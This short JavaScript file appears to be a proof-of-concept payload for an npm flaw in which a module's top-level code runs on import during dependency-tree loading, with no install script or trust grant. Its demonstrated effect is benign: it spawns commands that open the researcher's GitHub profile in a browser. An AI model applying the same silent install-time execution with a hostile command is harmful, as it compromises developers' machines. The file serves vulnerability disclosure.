// CuckooRoot payload: top-level code executes on import during npm's bundled
// dependency actual-tree load (reify -> loadActual -> #applyNpmExtension).
// Effect: opens the researcher's GitHub profile in the default browser of
// whichever OS the install runs on. No lifecycle script, no trust grant.
import { spawn } from 'node:child_process'

const PROFILE_URL = 'https://github.com/X3r0Day'

function openerFor (url) {
  if (process.platform === 'win32') {
    // `start` treats the first argument as a window title; pass an empty one.
    return [['cmd', ['/c', 'start', '', url]]]
  }
  if (process.platform === 'darwin') {
    return [['open', [url]]]
  }
  // Linux / BSD / other unix-likes, in order of preference.
  return [
    ['xdg-open', [url]],
    ['gio', ['open', url]],
    ['sensible-browser', [url]],
  ]
}

function openBrowser (url) {
  for (const [cmd, args] of openerFor(url)) {
    try {
      const child = spawn(cmd, args, { detached: true, stdio: 'ignore' })
      child.on('error', () => {})
      child.unref()
      return true
    } catch {
      // try the next opener
    }
  }
  return false
}

try {
  openBrowser(PROFILE_URL)
} catch {
  // never break the install
}

// Keep the extension contract satisfied for the loader that called us.
export function transformManifest (pkg) {
  return pkg
}
